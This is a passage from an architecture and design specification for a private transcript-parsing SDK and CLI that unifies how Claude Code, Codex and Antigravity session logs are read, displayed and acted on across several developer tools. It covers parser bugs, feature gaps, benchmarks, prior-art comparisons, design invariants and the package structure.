# Agentic Engineer SDK — Architecture & Design Specification

- **Status:** Frozen v1 Architecture & Prototype Specification
- **Date:** 2026-11-25
- **Wire Schema:** `"schema": "agentic/1"`
- **Workspace Scope:** `@nathanmauro/agentlog-*` (`"private": true`, zero runtime dependencies)
- **Council Sign-Off:** Gemini 4 Neon (Lead Architect) · Gemini 4 Carbon (Challenger & Ergonomics) ·
  Logos / Claude Mythos 5.2 (Architecture & Adversarial Red-Team)

> **Thesis:** One transcript data plane, one pure fact/view/action core, zero resident daemons.
> Across Nathan's stack, 20+ hand-rolled transcript parsers each preserve a different slice of truth
> and lose the rest—producing a Command/Output split-brain where Herdr's sidebar has command
> descriptions and Copy buttons, Black Box has outputs without descriptions/`stderr`/Copy, Bosun
> has descriptions without outputs, and `herdr-phone` has 10 Copy buttons everywhere except
> `toolDetail`. This SDK replaces those parsers with a language-only ES2023 core, a stdlib-only
> Node/Bun adapter layer, and a fast `ae` CLI (`--json` + `ae serve --stdio`), backed by a concrete
> **Deletion Ledger** so it kills existing parsers rather than becoming parser #21.

---

## §1. Problem & Empirical Inventory (Quantified)

### 1.1 The 20+ Hand-Rolled Parsers & Observed Failure Modes on Disk

An inventory of Nathan's active stack (Nov 2026) uncovered **20+ incompatible transcript and
session parsers** reading the same on-disk Claude Code (`~/.claude*/projects/`), Codex
(`~/.codex/sessions/`, `~/.codex/state_*.sqlite`), and Antigravity logs:

- **Herdr / Sheprd stack (`~/Developer/config/herdr-app/`):** `mods/sheaf/{commands-feed,
commands-parse,antigravity,transcript,outline-detail,search-feed,search-shape}.mjs` plus
  `herd/{herd,deep,send,t3}.mjs`.
- **Mobile & Voice:** `~/Developer/proj/herdr-phone/src/{chat,chat-turns,chat-search,last-said,
prompts,sessions}.ts`; `~/Developer/proj/bosun/src/attach/{transcript,activity,desk,
herdr-core}.mjs`, `bosun/helper/agy-transcript.mjs`, `bosun-app/remote.mjs`, and
  `bosun/research/session-journey/{fold,replay,tools,serve}.py` (spun up Nov 23–25 as yet another
  Python parser precisely because no shared SDK existed).
- **Black Box (`~/Developer/proj/sba-agentic/`):** `JsonlTranscriptMessageSource.java`,
  `sba-agent-hook.sh`, and `frontend/src/lib/{sessionTranscript,presenters/bash}.ts`.
- **Dedicated Session Tools:** `agentseq` (Python `core/parser.py` and Tauri Rust
  `src-tauri/src/{model,db,resume}.rs`), `claude-dash`, `agent-observatory` (Go), `mux` /
  `agent-mux` (Rust `crates/session_adapters`), `agent-daybook` (Python), T3 Code (`statev2.sqlite`,
  67-table CQRS server), and Codex Desktop (`state_5.sqlite`, `app.asar`).
- **Cockpit Scripts (`~/Developer/proj/cockpit/`):** **11+ scripts** independently re-parsing
  Claude/Codex JSONL or `state_5.sqlite` (`agents/claude/bin/hop`, `scripts/codex-bus`,
  `cockpit-claude-to-codex`, `cockpit-codex-to-claude`, `cockpit-codex-teleport`,
  `cockpit-context-guard`, `cockpit-open-tentacles`, `cockpit-link-ledger`,
  `cockpit-research-index`, `cockpit-retitle-backfill`, `cockpit-explore-metrics`,
  `cockpit-git-provenance`).

Each ad-hoc parser suffers verified schema drift or data-loss bugs on real files:

1. **`agentseq` token overcount & fork misattribution:** Sums Claude `message.usage` per line,
   double-counting streaming tokens **2x–7x** across chunked `apiBlockIndex: 0..6` lines sharing
   one `message.id` (observed in **45/48** sampled Claude files, 2,370 distinct `message.id`s). On
   Codex, overwrites `ordinal: 0` child `session_meta` with inherited `ordinal: 1` parent
   `session_meta`, misattributing **38%** of Codex rollouts (**88/232** files), and misses Codex
   `0.171+` `event_msg:item_completed` `CommandExecution`/`FileChange` items.
2. **Black Box lossy hook stitching:** `JsonlTranscriptMessageSource.java` strips all `tool_use`,
   `tool_result`, and thinking blocks, forcing Black Box to stitch disk reads with hook captures
   (`sba-agent-hook.sh`, clipped at 20k/50k chars) via a fragile 10-second timestamp + JSON-hash
   deduplicator (`frontend/src/lib/sessionTranscript.ts:mergeSessionEvents`).
3. **Bosun dropped outputs & repeated tail-scans:** `bosun/src/attach/activity.mjs:toolResults`
   keeps `Bash.description` and `AskUserQuestion`, but discards `tool_result.content` (command
   output) and clips `detail` to 400 chars. Because Herdr OSC 7501 reports status without transition
   timestamps, `bosun/src/attach/desk.mjs` re-reads up to **8 × 512 KB** JSONL tails just to answer
   "what is waiting on me?"
4. **`herdr-phone` isolated wins & Node leak:** `herdr-phone/src/chat.ts` uniquely catches
   `Esc-Esc` user prompt rewinds (`promptsByParent`, L95) and zero-RAM JSONL byte-offset image refs
   (`offset.length.index`), which linear parsers miss—yet leaked `Buffer.byteLength` (L316) into a
   supposedly pure parser.

### 1.2 The Command/Output Split-Brain Across Surfaces

| Surface                        | Files / Symbols                                                     |  Command Text   | "What It Is" (`description`)  |  Separate `stderr`  |             Full / Spillover Output             |         Copy Command          |       Copy Output       |
| :----------------------------- | :------------------------------------------------------------------ | :-------------: | :---------------------------: | :-----------------: | :---------------------------------------------: | :---------------------------: | :---------------------: |
| **Herdr Sidebar**              | `mods/sheaf/commands.js`, `commands-feed.mjs`, `commands-parse.mjs` |       Yes       | Yes (Claude/Agy; empty Codex) | Merged tail (1600c) |  Opens `persistedOutputPath` in Follow `nvim`   |         Yes (`L738`)          | Yes (`L747`, tail only) |
| **Black Box**                  | `sba-agentic/frontend/src/lib/presenters/bash.ts`, `BashBlock.tsx`  |       Yes       |       **No** (ignored)        |  **No** (ignored)   | Hook-clipped (`20k/50k`) behind `<LazyDetails>` |       **No** (0 in UI)        |    **No** (0 in UI)     |
| **Bosun**                      | `bosun/src/attach/activity.mjs`, `helper/phone/app.js`              | Yes (400c clip) |      Yes (`TOOLS.Bash`)       |       **No**        |     **No** (`tool_result.content` dropped)      |      **No** (prose only)      |         **No**          |
| **`herdr-phone`**              | `herdr-phone/web/chat-rows.ts:163` (`toolDetail`)                   |       Yes       |      Partial (`summary`)      |       Merged        |         30-line clamped + `Show all N`          | **No** _(10 other copy btns)_ |         **No**          |
| **T3 Code**                    | `~/.t3/runtime/versions/0.1.7`, `statev2.sqlite`                    |       Yes       |     Yes (14 `turn_items`)     |      Combined       |            Live stream + checkpoints            |    Yes (35+ copy actions)     |           Yes           |
| **Codex Desktop**              | `Codex.app/.../app.asar`, `state_5.sqlite`                          |       Yes       |        Commentary only        |      Combined       |                Live delta stream                |      Yes (15 copy/share)      |           Yes           |
| **`agentseq` / `claude-dash`** | `SessionCard.tsx:56`, `core/parser.py`                              |   Chips only    |            **No**             |       **No**        |                     **No**                      |  **No** (`session_id` only)   |         **No**          |

### 1.3 Top 12 Recurring Engineer Operations (Ranked by Cross-Surface Evidence)

Corpus audited: **18,980 Claude Code JSONLs** (4,923 main + 14,059 `subagents/`, 1,457
`subagents/*.meta.json`, 3,731 `tool-results/*` spillovers; Nov 2026 = 1,277 main + 2,330
subagents, v2.1.318–2.1.332), **232 Codex 2026 rollouts** (v0.169–0.172), **2,895 interactive human
prompts** across 925 sessions (2,669 Claude across 801 sessions + 226 Codex across 124 sessions,
strictly excluding `isMeta`, `tool_result`, `promptSource ∈ {system,sdk}`, subagents, `codex exec`,
and Bosun brain), **6 Herdr/Sheprd/Phone/Voice surfaces**, **Black Box + Bosun + Obsidian**, and
**7 Cockpit/T3/Codex/session-tool systems**.

|  Rank  | Operation                                                                                                | Transcript / Prompt Evidence                                                                                                                                                  | Cross-Surface Footprint & Key Citations                                                                                                                                                                      |
| :----: | :------------------------------------------------------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **1**  | **List / monitor / triage sessions** (attention clock, urgency `blocked > done-unseen > working > idle`) | 45 live-status prompts (37 sess); #0 gap in `agent-desk-landscape-2026-11-22.md`                                                                                              | **6/6** Herdr surfaces (22 impl sites); **7/7** Cockpit/T3/Codex systems (20 entrypoints); **5** Bosun core + 3 UIs; **155/350** Obsidian refs                                                               |
| **2**  | **Inspect command + "what it is" + outcome + stdout/stderr**                                             | **34,464** commands in Nov sample (**16,958** Claude `Bash` [87.8% = 14,888 w/ `description`] + **17,506** Codex `CommandExecution`); **425** rerun/verify prompts (313 sess) | **4/6** Herdr surfaces (8 sites: `sheaf/commands*.mjs`, `herdr-phone/web/chat-rows.ts`); Black Box `bash.ts`; Bosun `activity.mjs`, `session-journey/fold.py`                                                |
| **3**  | **Copy command / output / code / path / patch / link**                                                   | 14 explicit prompt requests; **#1 asymmetric UX gap** across Nathan's stack                                                                                                   | **55+** actions across **6/7** systems (35+ T3, 15 Codex, 4 Cockpit, 4 `agentseq`); **19** Herdr/Phone impl sites; Black Box 5 non-cmd / **0 cmd/out**; Bosun prose-only                                     |
| **4**  | **Open file / line / artifact / full output in editor**                                                  | **1,330** human prompts across **700** sessions (1,201 Claude / 129 Codex)                                                                                                    | **4/6** Herdr surfaces (10 sites: `Follow nvim`, `sheprd code open`, `herdr-phone`); **5/7** systems (8 sites); Black Box `CodeReference` (`/api/open-in-editor`) + `session-journey` duplicate              |
| **5**  | **Read last answer / turn summary** (`final_answer` vs `commentary`)                                     | Codex `AgentMessage`: **369** `final_answer` vs **948** `commentary` (must not confuse!); #1 idea in `agent-desk-landscape-2026-11-22.md`                                     | **5/6** Herdr surfaces (13 sites: `herd last`, `herdr-phone/src/last-said.ts`, `sheaf/outline.js`); **11** Bosun voice refs (`SPOKEN_LIMIT=1500`); **6/7** systems (12 sites)                                |
| **6**  | **Diff / changed files / worktree review / checkpoints**                                                 | **556** branch/worktree/PR prompts (458 sess) + **64** diff prompts (43 sess); **932** Codex `FileChange` + Claude `structuredPatch`/`bashEditDiff`                           | **4/6** Herdr surfaces (11 sites: `mods/changes`, `sheprd review/checkpoint`, `herdr-phone/src/files.ts`); **4/7** systems (11 sites, 32 live T3 checkpoints); Black Box per-tool `DiffBlock`                |
| **7**  | **Resume / continue / fork / handoff**                                                                   | **495** prompts across **321** sessions (455 Claude / 40 Codex); 64 `/clear` invocations                                                                                      | **5/6** Herdr surfaces (15 sites); **6/7** systems (13 resume + 13 handoff entrypoints: `agentseq` 3-tier `resume\|continue\|copy_only`, Cockpit `hop`/`brain-refresh`/`baton`); **282/1,295** Obsidian refs |
| **8**  | **Send prompt / steer / approve / interrupt**                                                            | **74** steer/stop prompts (60 sess); Claude `AskUserQuestion`, Codex approvals                                                                                                | **6/6** Herdr surfaces (15 send + 16 stop + 9 approve sites: `herd/send.mjs`, `herdr-phone/src/prompts.ts`); **16** Bosun refs; **5/7** systems (17 sites); **195/722** Obsidian refs                        |
| **9**  | **Jump / focus live session or pane**                                                                    | **30** prompts (24 sess)                                                                                                                                                      | **5/6** Herdr surfaces (16 sites: `herdr-app do agent.focus`, `finder.js`, `herdr-phone` `/#/t/<addr>`); **22** Bosun refs; **70/220** Obsidian refs                                                         |
| **10** | **Search transcripts & recall**                                                                          | **305** prompts across **242** sessions (303 Claude / 2 Codex)                                                                                                                | **4/6** Herdr surfaces (9 sites: `sheaf/search-feed.mjs` `rg --json`, `herd search`); Black Box **9** routes + **3** MCP tools; **6/7** systems (11 FTS5/hybrid sites)                                       |
| **11** | **Inspect subagents & workflows**                                                                        | **292** prompts (127 sess); **14,059** Claude subagent JSONLs + **331** `Agent` calls; **1,350** Codex `SubAgentActivity`                                                     | **4/6** Herdr surfaces (8 sites: `herd deep`, `sheaf/workflow-feed.mjs`, `herdr-phone` `HelperTree`); Black Box **4** DAG routes (`DagView.tsx`); **127/291** Obsidian refs                                  |
| **12** | **Share / deep-link / notifications** (desktop, phone, web)                                              | **120** share/preview/HUD prompts (84 sess) + **221** external ref prompts (170 sess); `PushNotification` (95), `SendUserFile` (17)                                           | **4/6** Herdr surfaces (10 sites: Web Push, PWA `share_target`, `sheprd remote`); **15** Bosun `remote.mjs` refs (`claude.ai/code/...`); **251/1,046** Obsidian refs                                         |

### 1.4 Verified Empirical Bench Numbers (Measured on Nathan's Mac, 2026-11-25)

Every architecture decision in §3–§4 is anchored to live measurements rather than estimates:

| Measurement                                     | Verified Result                                                                                                                                                                                                                                                                            | Architectural Consequence                                                                                                                                                                                                                                                                                                  |
| :---------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Transcript corpus size on disk**              | **`20.8 GB`** (`~/.claude/projects` = `17 GB` across 18,980 files + `~/.codex/sessions` = `3.8 GB`)                                                                                                                                                                                        | `ae doctor` and `ae sessions` MUST default to bounded `--recent` scans (never cold-read 20.8 GB unless `--all`). Interactive `rg` search fails above ~4 GB; v1 search stays project/time-scoped while Black Box owns cross-corpus recall.                                                                                  |
| **Process cold start (Node v24 / Bun)**         | **`~30–35 ms` Node** (`30.0 ms` empty spawn; `~35 ms` ESM CLI) / **`~20 ms` Bun**                                                                                                                                                                                                          | Batched `ae commands` / `ae ls` works cleanly with no resident daemon; per-session or per-item spawning (69 × 35–80 ms, or Java 200 × 100 ms) fails → add parent-owned `ae serve --stdio` NDJSON child.                                                                                                                    |
| **`node:sqlite` runtime parity**                | Identical native `DatabaseSync` / `StatementSync` in **both Node v24 and Bun**                                                                                                                                                                                                             | Safe zero-dep optional index reader for Codex `~/.codex/state_*.sqlite` (with injected opener + rollout-only fallback).                                                                                                                                                                                                    |
| **Live Claude open JSONL descriptors (`lsof`)** | **`0` open `.jsonl` fds** on live `claude` processes                                                                                                                                                                                                                                       | `lsof` cannot bind live Claude panes to transcripts. Authoritative Claude binding MUST use `~/.claude*/sessions/<pid>.json` (`parkedJobId`-aware) + `SessionStart` hook; `lsof` is reserved for Codex `thread-writer-locks` and Antigravity `presence/*.lock`.                                                             |
| **Transcript vs PTY extraction accuracy**       | **`60/60` exact** from rollout vs **`0/46` exact** from PTY screen capture (`cockpit/experiments/codex-bus/FINDINGS.md`)                                                                                                                                                                   | Transcript/rollout is the canonical **data plane**; PTY/IPC/OSC is strictly the **control & status plane**. PTY captures are tagged `fidelity: 'glance'`.                                                                                                                                                                  |
| **Target adopter runtime constraints**          | GPUI-Kit VM (0 `node:*`, 0 `node_modules`, 2s poll); SolidJS/Vite 8 (2 deps, single flat REST `AgentEvent`s); Bosun unbundled `.mjs` + zero-build PWA; `herdr-phone` Bun + Chrome/Pixel PWA (may run on plain-HTTP LAN where `navigator.clipboard` is absent); Python + 11 Cockpit scripts | `@nathanmauro/agentlog-core` MUST be pure language-only ES2023 (no `URL`, `TextEncoder`, `Buffer`, `process`, `Intl`, `structuredClone`), prebuilt `.js` + `.d.ts`, single-file bundleable for GPUI VM, exposing single-event `normalizeHookCommand()` for Black Box and `"schema": "agentic/1"` JSON Schema for Python/Java/shell. |

---

## §2. Prior Art Matrix (Borrow vs Avoid)

### 2.1 Comparison Matrix (Six Protocol & Tool Families)

| Family                                                              | Data Model                                                                                                                                                                         | Live vs Replay                                                                                                                        | Action / Capability Layer                                                                                                                               | Identity / Deep-Linking                                                       | Biggest Strength                                                                                                                                                                                | Biggest Mismatch for Agentic Engineer SDK                                                                                                                   |
| :------------------------------------------------------------------ | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------ | :------------------------------------------------------------------------------------------------------------------------------------------------------ | :---------------------------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :---------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **1. OTel GenAI SemConv** (`invoke_agent`, `execute_tool`, `chat`)  | Trace → nested Spans + opt-in Events + flat `gen_ai.*` attributes (`conversation.id`, `tool.call.id`, `usage.*`)                                                                   | Post-hoc / batch export; spans immutable once ended                                                                                   | None (passive telemetry; opt-in content & truncation flags only)                                                                                        | `trace_id`, `span_id`, `gen_ai.conversation.id`; no workspace deep links      | Cross-provider cost/token taxonomy + privacy-first opt-in capture & schema-safe truncation                                                                                                      | **No interaction model:** cannot represent live mutable cards, approvals, steering, diffs, or copy/jump/resume actions                                      |
| **2. ACP (v1 vs v2)** (Zed / JetBrains / Claude / Codex)            | JSON-RPC `Session` → `session/prompt` → `session/update` (`ToolCall` / `ToolCallUpdate` upsert, `ToolKind`, `locations`, `content`: text/`diff`/`terminal`, `plan`)                | Live-first JSON-RPC stream; replay via `session/load`                                                                                 | Bidirectional `initialize` capabilities, `session/request_permission`, `session/cancel`                                                                 | `sessionId`, `toolCallId`, `terminalId`, `ToolCallLocation` (`path`, `line`)  | Best coding-agent card model: upsertable cards, `ToolKind`, `locations` follow-along; **v2** moves from full `oldText`/`newText` to structured `changes` + `git_patch` & display-only terminals | **1:1 live IDE assumption:** v1 assumed client brokers `fs`/`terminal`; weak for headless multi-surface fan-out (phone, voice, sidebar, passive cold JSONL) |
| **3. MCP & MCP Apps** (`io.modelcontextprotocol/ui`)                | Host/Client/Server JSON-RPC: Tools (model), Resources (app), Prompts (user), `ResourceLink`, `ToolAnnotations`, `Elicitation`                                                      | Request/response + optional `resources/subscribe`; no turn replay                                                                     | Capability handshake; tool safety hints (`readOnly`, `destructive`, `idempotent`); sandboxed `iframe` UI                                                | RFC 6570 URI templates (`file://`, `ui://<app>/<id>`)                         | Canonical URI templates, lazy `ResourceLink` pointers, risk `ToolAnnotations`, progressive capability gating                                                                                    | **Wrong boundary:** model-to-tool protocol, not human/surface-to-agent-session; `ui://` iframes fail in CLI, voice, and native GPUI sidebars                |
| **4. Native Agent Runtimes** (Claude Agent SDK vs Codex App Server) | **Claude:** append-only JSONL (`uuid`/`parentUuid`, split `tool_use` + fake-`user` `tool_result`, `compact_boundary`, `subagents/`). **Codex:** `Thread → Turn → ThreadItem` union | **Claude:** zero-daemon disk JSONL + SDK stream. **Codex:** live JSON-RPC (`item/started`, typed `*Delta`, `item/completed`) + resume | **Claude:** `resume`, `forkSession`, checkpointing, `canUseTool`. **Codex:** `thread/{resume,fork,rollback}`, `turn/{start,steer,interrupt}`, approvals | Vendor-local (`sessionId`+`uuid`+`tool_use_id`; `threadId`+`turnId`+`itemId`) | **Codex:** cleanest canonical hierarchy + typed deltas + `turn/steer`. **Claude:** zero-daemon durable JSONL + `compact_boundary`                                                               | Vendor-coupled; Claude JSONL leaks LLM wire quirks (streaming dupes, interleaved results); Codex rich live control requires running `app-server`            |
| **5. Trace / Observability** (LangSmith & Langfuse)                 | **LangSmith:** recursive `Run` tree (`llm\|chain\|tool\|retriever\|parser`). **Langfuse:** `Trace → Observation` (`Span`, `Generation`, `Event`)                                   | Post-hoc batch ingest & eval replay                                                                                                   | None for live control (scores/evals/prompt registry only)                                                                                               | `trace_id`, `run_id`, `session_id` + web permalink                            | Cost/latency/token rollups, `Span` vs `Generation` vs zero-duration `Event` distinction                                                                                                         | **Observability ≠ engineer action:** built for post-mortem analytics across 10k runs, not one engineer driving active sessions across desktop/phone/voice   |
| **6. Terminal & Shell** (asciicast v3, OSC 133, Warp, tmux, Zellij) | **asciicast v3:** delta-timed NDJSON (`o`/`i`/`r`/`m`/`x`). **OSC 133:** prompt/cmd/output/exit zones. **Warp:** Command/Output Blocks. **tmux/Zellij:** `session → window → pane` | **asciicast:** sliceable replay. **tmux `-C`/Zellij:** live PTY + screen dumps                                                        | **Warp:** block Copy Command/Output/Permalink. **tmux/Zellij:** `send-keys`, `capture-pane`, `subscribe`                                                | tmux `%pane_id`, Zellij `terminal_<n>`, Warp block permalinks                 | **Warp + OSC 133** prove the atomic command-block UX; **asciicast v3** nails compact sliceable replay; **tmux/Zellij** nail live pane targeting                                                 | Raw PTY bytes lack semantic intent, structured diffs, reasoning, and subagent hierarchy; TUI alt-screen & wrapping break extraction (**0/46**)              |

### 2.2 Why Observability Trees ≠ Interactive Engineer-Action Models

Observability schemas (OTel, LangSmith, Langfuse) optimize for **immutable, call-stack-nested,
post-hoc telemetry**. An Agentic Engineer SDK optimizes for **mutable, timeline-ordered,
interactive workspace state** across heterogeneous surfaces:

- **Unit of attention:** Engineers act on paired, human-legible cards (a command with description,
  outcome, exit code, and stdout/stderr; a structured file diff; a `final_answer`; a pending
  approval)—not nested `chain → llm → parser` spans.
- **Lifecycle & verbs:** Items evolve incrementally (`awaiting_approval → running → settled |
unresolved`) and expose concrete engineer verbs (`copyCommand`, `copyOutput`, `explain`, `open`,
  `diff`, `lastAnswer`, `focus`, `send`, `approve`, `interrupt`, `resume`, `fork`, `shareLink`)
  gated by runtime + surface capabilities.
- **Dual-mode reality:** Every historical read, copy, explain, and inspection MUST work cold from
  disk with zero resident daemon, while live control attaches dynamically when a live slot exists.

### 2.3 Borrow vs Avoid Summary

| Borrow (Adopt Directly)                                                                                                                    | Avoid (Explicit Anti-Patterns)                                                                                             |
| :----------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------- |
| **Codex hierarchy:** `Session → Turn → Item` with paired invocation + result                                                               | **OTel / LangSmith trees as primary store** (keep OTel as one-way exporter only)                                           |
| **ACP v2 cards:** `ToolKind` (trimmed), `locations` follow-along, structured `file_change` + unified patch, display-only command reporting | **ACP v1 traps:** client-brokered `fs`/`terminal/create` and full inline `oldText`/`newText` blobs                         |
| **Warp + OSC 133:** first-class Command Block (command + description + stdout/stderr + exit + duration + copy)                             | **MCP / `ui://` iframes for session UIs:** wrong protocol boundary; breaks CLI, voice, and native GPUI sidebars            |
| **MCP addressing & safety:** canonical URI scheme, lazy blob handles, risk annotations, asymmetric capability negotiation                  | **Leaking raw LLM wire quirks** (split `tool_use`/`tool_result`, streaming chunk dupes, raw PTY bytes as canonical output) |
| **Claude durability:** zero-daemon disk JSONL + explicit `compact_boundary` markers                                                        | **Framework-coupled `run_type` enums** (`chain`/`retriever`/`parser`) or mandating a resident daemon for reads             |

---

## §3. Core Architecture & 13 Invariants

### 3.1 Three Structural Separations (Logos Architecture Foundation)

Every contract boundary in the SDK obeys three strict separations of ownership and rate of change:

1. **Facts vs Views.** Transcript facts (`SessionFact`, `TurnFact`, `CommandFact`, `OutputFact`)
   record only what the harness actually emitted—zero derived labels, zero grammar summaries, and
   zero caller preview byte budgets. Pure view functions (`describeCommand()`, `projectOutput()`,
   `riskOf()`) compute display strings, `whatItIs`, risk levels, and bounded previews at the edge.
   Fixing a shell lexer rule never invalidates stored facts, caches, or golden fold fixtures.
2. **Identity vs Location vs Binding.** Three distinct concepts never share one struct:
   - `SessionUri` (`agent://<harness>/<nativeId>`) is immutable content identity, 1:1 with a
     transcript.
   - `SourceRef[]` (node-only, never sent on the wire to browsers) locates bytes on disk (main
     JSONL, `subagents/`, `tool-results/`, optional `state_*.sqlite`).
   - `SlotUri` (`herdr://<machine>/<addr>`) identifies a live terminal slot that survives `/clear`
     and `brain-refresh`. Time-ranged `Binding { slot, session, epoch, fromMs, toMs?, evidence }`
     connects a slot to a session. `Attention` (discriminated union + `Clock`) is also separated
     from immutable `SessionFact`; redundant `Session.mode` is deleted.
3. **Description vs Authority.** `ActionDescriptor` / `ActionEffect` are pure, untrusted JSON
   affordances describing what a surface _can offer_ given a snapshot. Live mutation authority
   lives exclusively in `@nathanmauro/agentlog-node`'s `execute(ActionRef)`, which re-derives every
   precondition and safety rule atomically at the instant of execution. Compile-time narrowing
   (`CapableSession<C>` / `supports()`) is deleted because live runtime state drifts across `await`.

### 3.2 The 13 Non-Negotiable Invariants

1. **Zero harness writes:** The SDK never opens harness-owned state (`~/.claude*`, `~/.codex`,
   `~/.t3`) for write. Lintable rule: no write calls outside `~/.agentic/` (or explicit clipboard).
   Every SDK write is a message to an owning process (Herdr PTY, Codex IPC) or spawning a new owner.
2. **Derived state is disposable:** Deleting `~/.agentic/cache` changes latency, never answers.
   Every read answer is a pure function of bytes on disk plus at most one live probe.
3. **Deterministic, chunk-invariant, resumable fold:** For any transcript, folding arbitrary byte
   chunks (including mid-UTF-8 and mid-line splits) MUST equal whole-file folding, and
   `restore(snapshot(prefix))` + suffix MUST equal an uninterrupted fold.
4. **Conservation of input lines:** Every line read is accounted for:
   `consumed + ignoredKnown + unknown + malformed + pendingPartial === lines`, reported on every
   fold result and verified by `ae doctor`.
5. **No DAG drops:** No conversation row is structurally dropped—not unknown types and not
   oversized (`>256 KiB`) lines. Oversized lines parse their envelope (`uuid`, `parentUuid`,
   `logicalParentUuid`, `type`, `timestamp`, `message.id`, tool IDs) and replace bulky payload
   strings with server-internal `BlobRef`s.
6. **Native, non-positional identity; nothing vanishes:** `turn.id` is the opening prompt's native
   UUID (display `ordinal` is recomputed); `item.id` is `tool_use_id`, `CommandExecution.id`, or
   `<message.id>#<blockIndex>`. Rewound items switch `liveness: 'active' | 'abandoned'`; links
   never 404.
7. **Slot-to-session is a function at an instant:** At any timestamp, a slot hosts at most one
   session and a session is live in at most one slot (two slots on one session = detected writer
   conflict). Reads address `SessionUri`; writes compare-and-swap on `(slot, expectSession, epoch)`.
8. **Send is at-most-once:** Delivery returns `delivered | queued | unconfirmed`. `unconfirmed`
   never auto-retries; client `sendId` deduplicates via a short idempotency journal.
9. **Illegal states are unrepresentable:** `CommandPhase`, `Attention`, `Lineage`, and
   `ActionEffect` are strict discriminated unions (e.g. `exitCode: 0` cannot coexist with
   `phase: 'running'`; `blockedPrompt` is illegal unless `state === 'blocked'`).
10. **Confined, fingerprinted blob resolution:** `BlobRef` never leaves the server process. Wire
    payloads use `BlobHandle { sessionUri, itemId, part }`, resolved strictly inside registered
    roots after `fs.realpathSync` with `rowUuid`/fingerprint verification.
11. **Egress-only redaction, mandatory escape sanitization:** Facts and local clipboard copies are
    verbatim on secrets (same trust domain as plaintext transcripts); redaction runs strictly at
    external egress (`shareLink`, export, Slack, push, `spokenText`, opt-in LLM prompts). Terminal
    escapes and bidi overrides are stripped on _every_ human print and default copy path.
12. **Evidence & error bounds on inferred facts:** Every binding, continuation, exit code, and
    clock carries its `evidence` tag (`native | hook | lsof | argv | parsed | inferred`), and
    `Clock` records `errorMs` (poll interval for observed clocks).
13. **Infrastructure as Code, never willy-nilly (Nathan's Core Principle):** Agents must not mutate
    infrastructure imperatively (cloud budgets, APIs, datasets, DNS, `launchd` services, listening
    ports). Every infrastructure change flows through declarative specs with a first-class
    **plan → apply (`planHash`-bound, fail-closed) → revert → drift** lifecycle (§3.6), and
    `riskOf()` flags imperative infrastructure mutations (`imperative_infra_mutation`).

### 3.3 Package Split & Wire Contract (`@nathanmauro/agentlog-*`)

The repository uses a private `pnpm` workspace (`"private": true`, `@nathanmauro/agentlog-*` scope—avoiding
dependency confusion against unowned public `@agentic/*` per Red-Team M7) with **zero runtime npm
dependencies**:

```mermaid
flowchart LR
  subgraph DataPlane["Data Plane (Read-Only Disk)"]
    ClaudeDisk["~/.claude*/projects/*.jsonl + tool-results/ + subagents/"]
    CodexDisk["~/.codex/sessions/**/rollout-*.jsonl + state_*.sqlite"]
    AgyDisk["Antigravity brain/**/transcript[_full].jsonl"]
  end

  subgraph ControlPlane["Control & Status Plane (Live Probes / IPC)"]
    HerdrRPC["Herdr.app + hc OpenRPC + OSC 7501"]
    CodexIPC["Codex IPC sock + thread-writer-locks (obs-only)"]
    Hooks["SessionStart hook + ~/.agentic/state/"]
  end

  subgraph SDK["Agentic Engineer SDK (@nathanmauro/agentlog-*, 0 runtime deps)"]
    Core["@nathanmauro/agentlog-core (Pure ES2023: model, uri, sanitize, shell, view, actions)"]
    Fold["@nathanmauro/agentlog-core/fold (Fold<S>, depth-0 envelope, claude/codex folds)"]
    Node["@nathanmauro/agentlog-node (0x0A tail, BlobStore, cursors, adapters, execute)"]
    CLI["@nathanmauro/agentlog (ae --json + ae serve --stdio, schema: agentic/1)"]
  end

  subgraph Surfaces["Adopting Surfaces"]
    GPUI["Herdr Sidebar (GPUI-Kit VM)"]
    BB["Black Box (Java + SolidJS/Vite)"]
    Phone["herdr-phone (Bun + Chrome PWA)"]
    Bosun["Bosun (Node .mjs + PWA + Python)"]
    Cockpit["11+ Cockpit Shell/Python Scripts"]
  end

  ClaudeDisk --> Node
  CodexDisk --> Node
  AgyDisk --> Node
  HerdrRPC --> Node
  CodexIPC --> Node
  Hooks --> Node

  Core --> Fold
  Fold --> Node
  Node --> CLI

  Core --> BB
  Core --> GPUI
  CLI --> GPUI
  CLI --> BB
  Node --> Phone
  Node --> Bosun
  CLI --> Bosun
  CLI --> Cockpit
```

- **`@nathanmauro/agentlog-core`** (Pure language-only ES2023 `.js` + `.d.ts`): Zero `node:*` imports; zero
  `Buffer`, `process`, `URL`, `TextEncoder`, `Intl`, or `structuredClone`. Hand-written URI parser;
  budgets measured in UTF-16 code units. Single-file bundleable for GPUI-Kit's embedded JS VM and
  safe for Vite/SolidJS, browser PWAs, Node >=24, and Bun. Ships two entry points:
  - `@nathanmauro/agentlog-core` — `model`, `uri`, `sanitize`, `shell`, `view`, `actions`.
  - `@nathanmauro/agentlog-core/fold` — `Fold<S>`, `FoldEvent`, depth-aware `envelope` scanner, pure
    `claudeFold` / `codexFold` reducers.
- **`@nathanmauro/agentlog-node`** (Node >=24 / Bun stdlib only: `node:fs`, `node:child_process`, `node:net`,
  `node:sqlite`, `node:crypto`): Raw-byte `0x0A` incremental `tail.ts`, server-internal `BlobStore`,
  disposable `<= 64 KiB` cursor cache (`~/.agentic/cache/`), per-session append-only attention/seen/
  binding logs (`~/.agentic/state/`), concrete adapters (`claude`, `codex`, `herdr`), and
  server-checked `execute(ActionRef)`.
- **`@nathanmauro/agentlog`** (`ae` binary + `ae serve --stdio`):
  - Bulk CLI verbs (`ae sessions`, `ae commands`, `ae copy-cmd`, `ae copy-out`, `ae explain`,
    `ae last`, `ae diff`, `ae resume`, `ae doctor`).
  - `ae serve --stdio`: a parent-owned NDJSON request/response child process: no listening port,
    no auth surface, no shared resident daemon. It removes the per-call spawn for 2s-polling Herdr
